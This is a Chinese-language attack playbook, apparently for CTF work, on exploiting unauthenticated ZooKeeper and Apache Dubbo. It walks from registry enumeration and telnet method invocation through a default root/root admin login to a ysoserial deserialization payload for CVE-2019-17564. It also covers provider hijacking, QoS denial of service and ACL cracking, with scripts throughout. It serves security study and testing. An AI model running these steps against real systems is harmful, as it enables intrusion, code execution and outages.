---
title: ZooKeeper 未授权与 Dubbo 服务面
categories: ["web"]
topics:
  - ZooKeeper 四字命令与 2181 未授权
  - /dubbo 注册节点枚举与内网拓扑泄露
  - ZooKeeper ACL 与 setAcl 提权
  - Dubbo 二进制协议头与 telnet 直调
  - Dubbo QoS 22222 运维端口
  - CVE-2019-17564 与 CVE-2021-25641
signals:
  - 2181 端口回显 imok
  - 响应含 Zookeeper version 或 zk_version
  - 报文字节以 0xdabb 开头
  - URL 中出现 dubbo://
  - 20880 出现 dubbo> 提示符
  - 页面标题含 Dubbo Admin
load_when: 端口扫描出现 2181/20880/22222/38080，或抓到 dubbo:// 协议 URL、ZK 注册中心地址、imok 回显时加载；用于从注册中心反推内网 Dubbo 服务并直接调用方法
---

> **适用版本**：ZooKeeper 3.4.x–3.9.x（4LW 白名单自 3.5.3 起引入）、Dubbo 2.6.x / 2.7.x / 3.x
> **最后更新**：2026-12-06
> **覆盖**：4LW 与 AdminServer、znode 与 `/dubbo` 节点、ACL 读写、16 字节协议头、telnet 直调、QoS、CVE-2019-17564、CVE-2021-25641
> **参考**：ZooKeeper Admin 文档、Dubbo `ExchangeCodec` 源码、Dubbo QoS 文档、NVD

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ZK 是注册中心，Dubbo provider 把 `ip:port` 写进 znode。**2181 可读 ≈ 内网 provider 清单白送**，所以它是这条链上性价比最高的入口。

| 端口 | 服务 | 判断依据 |
|---|---|---|
| 2181 | ZooKeeper clientPort | `ruok` 返回 `imok`，`srvr` 返回 `Zookeeper version:` |
| 2888 / 3888 | 集群内部通信 / 选举 | 仅集群模式出现，外部通常连不上 |
| 8080 | ZK AdminServer（3.5.0+） | `GET /commands/stat` 返回 JSON |
| 20880 | Dubbo provider | 连上出现 `dubbo>` 提示符，`ls` 有服务列表 |
| 22222 | Dubbo QoS | 明文文本命令，`help` 列命令 |
| 38080 | Dubbo Admin（旧版 8080） | 登录页，默认 `root/root` |

首轮指纹先单发包确认，别一上来全量扫：

```bash
printf 'ruok' | nc -nv 10.0.0.5 2181     # imok
printf 'srvr' | nc -nv 10.0.0.5 2181     # Zookeeper version: 3.4.14-...
printf 'mntr' | nc -nv 10.0.0.5 2181     # zk_version / zk_server_state / zk_znode_count
nc -nv 10.0.0.7 20880                   # 看是否说 telnet
```

- `ruok` 有 `imok` 但 `srvr` 空：3.5.3+ 白名单收紧，默认只放行 `srvr`。
- 2181 立即 RST / 20880 无提示符：前者多半只监听本机（转 8080 AdminServer），后者可能是 triple 或 TLS（用 `curl --http2-prior-knowledge`）。

## 核心知识点

### 四字命令（4LW）与白名单

四字命令直接明文发到 2181，无需握手：

| 命令 | 作用 | 侦察价值 |
|---|---|---|
| `ruok` | 存活探测，返回 `imok` | 最小指纹 |
| `srvr` | 版本、延迟、连接数、znode 数 | 版本定位可用 CVE |
| `stat` | 客户端连接列表（IP:port） | **泄露连上来的内网 IP** |
| `dump` | 会话与临时节点（仅 leader） | session id + ephemeral 节点 |
| `envi` | 环境变量与 JVM 参数 | 启动路径、主机名、`-Dzookeeper*` |
| `mntr` | 监控指标 KV | `zk_znode_count`、`zk_num_alive_connections` |
| `cons` | 连接收发详情 | 哪个客户端在活跃读写 |
| `wchs/wchc/wchp` | watch 汇总/按连接/按路径 | 量大易拖死服务，慎用 |

**3.5.3 起四字命令需 `zookeeper.4lw.commands.whitelist`，默认只含 `srvr`**。看到只有 `srvr` 有输出不是命令写错，是白名单收紧。同时 3.5.0 引入内嵌 Jetty 的 AdminServer（默认开启、默认 8080、`admin.serverAddress` 默认 `0.0.0.0`），把同一批命令以 JSON 暴露：`GET /commands/stat|mntr|dump`。它**不受 4LW 白名单限制**，4LW 关死时优先试 8080。

### znode 结构与 `/dubbo` 枚举

Dubbo 2.x 接口级注册把每个 provider 写成临时节点：

```
/dubbo/<interface>/providers      # 提供者 URL 列表（临时节点）
/dubbo/<interface>/consumers      # 消费者
/dubbo/<interface>/routers        # 路由规则
/dubbo/<interface>/configurators  # 覆盖规则（可写，可篡改参数）
```

节点内容是 URL 编码过的 Dubbo URL，解码后：

```
dubbo://10.0.0.7:20880/com.example.api.UserService?anyhost=true&application=user-provider
  &dubbo=2.7.3&interface=com.example.api.UserService&methods=getUser,listUser
  &pid=1&side=provider&version=1.0.0
```

一行 URL 给出**内网 IP、端口、Dubbo 版本、方法名、group/version、应用名**。方法名决定 telnet `invoke` 能调什么，版本决定 `dubbo=2.7.0~2.7.4` 是否命中 CVE-2019-17564。

```bash
./zkCli.sh -server 10.0.0.5:2181
ls /                                             # /dubbo /zookeeper /nacos
ls /dubbo                                        # 全部接口名
get /dubbo/com.example.api.UserService/providers
```

`ls /dubbo` 一次拿到全部接口名，既是资产清单也是**构造反序列化 payload 的类名来源**（gadget 见 `knowledge/web-hessian-deserialization.md`）。

### ACL 与 setAcl

```bash
getAcl /dubbo/com.example.api.UserService/providers
# 'world,'anyone  /  'digest,'admin:xxxx  /  'ip,'10.0.0.0/24
```

- 全 `world:anyone` → 可读可写，`create` 假 provider 节点即可劫持流量、抓调用参数。
- 部分节点有 ACL → 父节点 `world:anyone` 时 `ls` 仍泄露接口名，只是 `get` 失败。
- `setAcl` 在默认 ACL 为 `world:anyone` 时不校验身份，可改节点 ACL 造成 provider 无法更新注册（DoS）。

### Dubbo 16 字节协议头

`ExchangeCodec.HEADER_LENGTH = 16`，固定头 + body：

| 偏移 | 长度 | 字段 | 说明 |
|---|---|---|---|
| 0 | 2 | magic | 固定 `0xdabb` |
| 2 | 1 | flag | bit7 `0x80` 请求 / bit6 `0x40` twoway / bit5 `0x20` event；低 5 位 `0x1f` 是 **serialization id** |
| 3 | 1 | status | 仅响应有效（20=OK） |
| 4 | 8 | request id | long，响应回同一 id |
| 12 | 4 | body length | int |

源码写法 `header[2] = (byte) (FLAG_REQUEST | serialization.getContentTypeId())` —— **序列化方式由客户端在报文里自选**，服务端到 2.7.8+ 才校验允许列表，这正是 CVE-2021-25641 的根因。serialization id 取值各版本略有差异（hessian2=2、java/jdk=3、nativejava=7 一类），**抄 payload 前按目标版本实测**。

### telnet 直调与 QoS

`ExchangeCodec extends TelnetCodec`：非 `0xdabb` 开头的流量被当 telnet 命令处理，所以 `telnet ip 20880` 后可直接：

```text
dubbo> ls                                   # 已注册服务
dubbo> ls -l com.example.api.UserService    # 方法签名
dubbo> invoke com.example.api.UserService.getUser(1)
dubbo> ps / count / trace / status / help
```

`invoke` 是**真正的服务端方法调用**，参数按 Java 字面量解析，不依赖 gadget —— 只要方法本身有危害（`deleteUser`、`executeCmd`）就能打。

2.7.1+ / 3.x 另开 QoS 端口 22222，命令含 `help`/`ls`/`online`/`offline`/`ready`/`live`/`version`（3.x 还有 `serializeCheck`、`metrics`）。`offline` 可把 provider 摘掉造成中断。默认 `qos.accept.foreign.ip=false`（仅本机），被改成 `true` 的部署不少。3.x 把 `ls`/`invoke` 重组进 `dubbo-rpc-dubbo`，个别版本命令不全，**可用性需实测**。

### 两个 CVE 的触发前提

- **CVE-2019-17564**：2.7.0–2.7.4 且 provider 启用 `dubbo-rpc-http-invoker`（HTTP remoting，≥2.5.0 可选组件）时，`HttpInvokerServiceExporter` 对请求体做 Java 原生反序列化；特征是 HTTP 端口收 `Content-Type: application/x-java-serialized-object`。2.7.5 修复。
- **CVE-2021-25641**：< 2.7.8 或 < 2.6.9，篡改 16 字节头 flag 低 5 位的 serialization id，绕过服务端序列化协议限制。

边界：Hessian 反序列化与泛化调用细节见 `knowledge/web-hessian-deserialization.md`；Nacos 见 `knowledge/web-nacos-config.md`；triple 的 gRPC 面见 `knowledge/web-grpc-web-reflection.md`。

## 攻击链与解题流程

### Step 1 · 确认 2181 是否真未授权

**目的**：把「端口开着」升级成「能读注册数据」。

**命令**：

```bash
printf 'ruok' | nc -w 3 10.0.0.5 2181
printf 'srvr' | nc -w 3 10.0.0.5 2181
printf 'stat' | nc -w 3 10.0.0.5 2181 | head -40
```

**失败分支**：

- 无回显但连上：白名单收紧，只试 `srvr`，并转 8080 `/commands/stat`。
- 直接 RST：端口不在外网，把 2181 当内网横向目标。

### Step 2 · 枚举 `/dubbo` 导出 provider 清单

**目的**：拿到内网 IP、端口、接口名、方法名、版本。

**命令**：

```bash
./zkCli.sh -server 10.0.0.5:2181 <<'EOF'
ls /
ls /dubbo
get /dubbo/com.example.api.UserService/providers
EOF
```

**失败分支**：

- `ls /dubbo` 报 `NoNode`：Dubbo 3 应用级注册，改看 `/services`、`/dubbo/metadata`；或注册中心是 Nacos。
- `get` 报 `NoAuth`：节点有 digest ACL，但 `ls` 仍泄露接口名，直接进 Step 3。
- 内容全是 `%3A%2F%2F`：URL 编码，用 `urllib.parse.unquote` 解码，别手工替换。

### Step 3 · telnet 直连 provider

**目的**：确认 20880 可交互，拿到方法签名后直接调。

**命令**：

```bash
printf 'ls -l\n' | timeout 5 nc 10.0.0.7 20880
telnet 10.0.0.7 20880            # 再输入 ls / ls -l com.x.Service / invoke ...
```

**失败分支**：

- 无 `dubbo>` 提示符：防火墙挡了、或 triple 协议。`nmap -sV -p20880` 看指纹，triple 转 gRPC 专文。
- `ls` 回 `Unknown command`：3.x 精简了 telnet 命令，先 `help` 看剩余命令。
- 报 `Forbid invoke` / 需要 token：provider 开了校验，token 就在 Step 2 的 URL 里，带上重试。

### Step 4 · Dubbo Admin 控制台

**目的**：用图形化清单省去手拼协议。

**命令**：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://10.0.0.9:38080/
curl -s -c /tmp/c.txt -d 'username=root&password=root' http://10.0.0.9:38080/login
```

**失败分支**：

- 登录 302 回登录页：默认口令被改，试 `admin/admin`、`dubbo/dubbo`。
- 404：旧版在 8080，或部署在 `/dubbo-admin/` 子路径。
- 列表空：Admin 连的注册中心不是 Step 2 那个，去配置页取真实 ZK 地址。

### Step 5 · 视版本走反序列化面

**目的**：telnet 不可用时从 HTTP remoting 拿代码执行。

**命令**：

```bash
java -jar ysoserial.jar CommonsCollections6 'touch /tmp/pwn' > /tmp/p.bin
curl -s --data-binary @/tmp/p.bin \
  -H 'Content-Type: application/x-java-serialized-object' \
  http://10.0.0.7:8080/com.example.api.UserService
```

**失败分支**：

- 400/415：没开 HTTP remoting，回 Step 3 的 telnet 路线。
- `ClassNotFoundException`：gadget 不在 classpath，换 `CommonsBeanutils1`/`Jdk7u21`，或先用 dnslog 验证反序列化点（见 hessian 专文）。
- 目标 ≥2.7.8：serialization id 被白名单校验，CVE-2021-25641 不成立，转找业务方法。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|---|---|---|
| 4LW 白名单收紧 | ZK ≥3.5.3 只配 `srvr` | 只剩 `srvr`，转 AdminServer 8080 的 `/commands/*` |
| AdminServer 暴露 | 默认开启、绑 0.0.0.0 | `/commands/stat|mntr|dump` 返回 JSON，绕开 4LW 白名单 |
| Dubbo 3 应用级注册 | 3.x 默认应用级发现 | 路径变 `/services/<app>/<ip:port>`，接口名在 `/dubbo/metadata` |
| 只读 follower | 集群 follower 也接受读 | `srvr` 显示 `Mode: follower`，读不变、写会 `NotLeader` |
| telnet 命令被裁 | Dubbo 3.x | `ls`/`invoke` 可能缺失，试 `help`、`status`、`log` |
| QoS 未授权 | 22222 且 `qos.accept.foreign.ip=true` | `offline <service>` 摘流量，先 `help` 确认命令 |
| provider 开 token | URL 带 `token=xxx` | telnet 被拒，但 token 明文在 URL 里，抄出来带上 |
| triple 协议端口 | Dubbo 3 `tri` 协议 | 20880 不说 telnet，改走 HTTP/2 + gRPC reflection |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| `zkCli.sh` | 随 ZK 发行版（3.4+） | 交互式 znode 读写 |
| `nc` / `ncat` | 任意 | 四字命令、telnet 探测 |
| `kazoo`（Python） | 2.9+ | 脚本化批量枚举 |
| `ysoserial` | 0.0.6 | HTTP remoting / Hessian gadget |
| `dubbo-admin` | 0.3+ | 服务列表（默认 `root/root`） |

### 脚本 1 · 批量枚举 `/dubbo` 并解码 provider URL

```bash
#!/usr/bin/env bash
# 用法: ./zk-dump.sh 10.0.0.5 2181
ZK_HOST="${1:?zk host}"; ZK_PORT="${2:-2181}"
IFACES=$(printf 'ls /dubbo\nquit\n' | ./zkCli.sh -server "$ZK_HOST:$ZK_PORT" 2>/dev/null \
         | grep '^\[' | tr ',' '\n' | tr -d '[] ')
for i in $IFACES; do
  echo "== $i"
  printf 'get /dubbo/%s/providers\nquit\n' "$i" | ./zkCli.sh -server "$ZK_HOST:$ZK_PORT" 2>/dev/null \
    | grep -o 'dubbo%3A[^,]*' \
    | python3 -c 'import sys,urllib.parse;[print(urllib.parse.unquote(l.strip())) for l in sys.stdin]'
done
```

### 脚本 2 · 直发 16 字节头做协议指纹

```python
#!/usr/bin/env python3
import socket, struct, sys
host, port = sys.argv[1], int(sys.argv[2])
flag = 0x80 | 0x40 | 2                      # 请求 + twoway + hessian2
hdr = struct.pack('>HBBqI', 0xdabb, flag, 0, 1, 0)
s = socket.create_connection((host, port), timeout=4)
s.sendall(hdr)
try:
    d = s.recv(16)
    print('magic', d[:2].hex(), 'flag', d[2] if len(d) > 2 else None)
except socket.timeout:
    print('无响应：可能非 dubbo 或拒绝空 body')
finally:
    s.close()
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 把「2181 可连」当「有数据」 | `ruok` 有 `imok`，`ls /` 报 `NoAuth` | `getAcl /` 看是否 `world:anyone` |
| 忘了 4LW 白名单 | `srvr` 正常、`stat`/`dump` 空 | 先 `srvr` 取版本，≥3.5.3 预期只剩白名单命令 |
| znode 内容当明文 | 一长串 `%3A%2F%2F` | `urllib.parse.unquote` |
| 误判 Dubbo 端口 | 20880 无 `dubbo>` | `nmap -sV`；triple 用 `curl --http2-prior-knowledge` |
| 把 CVE-2019-17564 当默认成立 | 2.7.9 仍去打 HTTP remoting | 先确认 provider 是否启用 http remoting，再看版本区间 |
| telnet 用短类名 | `invoke UserService.getUser(1)` 类找不到 | 必须用接口全限定名，照抄 URL 的 `interface=` |
| QoS 扫不到就排除 | 22222 关闭或仅本机 | 看启动参数有无 `qos-port`，别把「连不上」当「没有」 |
| 跨会话写临时节点 | `create` 成功但消费端看不到 | ephemeral 绑定 session，脚本保持同一连接 |

## 进阶方向

- **Dubbo 3 应用级注册解析**：`/services/<app>/<ip:port>` 只给应用名，接口与元数据在 `/dubbo/metadata/<app>` 的 `MetadataInfo`，需再解一层 JSON 才能拼 `invoke` 类名。
- **QoS 命令面**：`offline`/`online` 控流量，3.x 的 `serializeCheck` 可能主动触发序列化检查，可在有日志的环境下比响应差异。
- **ZK ACL 爆破**：`getAcl` 拿到的 `digest:user:base64(sha1(user:pass))` 可离线爆破，常见弱口令能直接换出写权限。
- **与 Nacos / Eureka 混部**：ZK 读不到时，同一批内网 IP 常还有 8848 或 8761，横向价值等价。

## 参考来源

- [ZooKeeper 3.5.9 Administrator's Guide（4LW 白名单、AdminServer）](https://zookeeper.apache.org/doc/r3.5.9/zookeeperAdmin.html) （访问于 2026-12-06）
- [ZooKeeper 3.5.9 Programmer's Guide（ACL、znode、watch）](https://zookeeper.apache.org/doc/r3.5.9/zookeeperProgrammers.html) （访问于 2026-12-06）
- [Dubbo `ExchangeCodec`（16 字节头、0xdabb、flag 位）](https://github.com/apache/dubbo/blob/3.2/dubbo-remoting/dubbo-remoting-api/src/main/java/org/apache/dubbo/remoting/exchange/codec/ExchangeCodec.java) （访问于 2026-12-06）
- [Dubbo QoS 概述](https://cn.dubbo.apache.org/zh-cn/overview/mannual/java-sdk/reference-manual/qos/overview/) （访问于 2026-12-06）
- [Dubbo QoS 命令列表](https://cn.dubbo.apache.org/zh-cn/overview/mannual/java-sdk/reference-manual/qos/qos-list/) （访问于 2026-12-06）
- [Apache Dubbo Admin 默认账号密码公告](https://dubbo.apache.org/en/overview/notices/admin/) （访问于 2026-12-06）
- [apache/dubbo-admin 仓库（README 默认 root/root）](https://github.com/apache/dubbo-admin) （访问于 2026-12-06）
- [NVD · CVE-2019-17564（Dubbo HTTP remoting 反序列化）](https://nvd.nist.gov/vuln/detail/CVE-2019-17564) （访问于 2026-12-06）
- [NVD · CVE-2021-25641（Dubbo 序列化协议协商绕过）](https://nvd.nist.gov/vuln/detail/CVE-2021-25641) （访问于 2026-12-06）
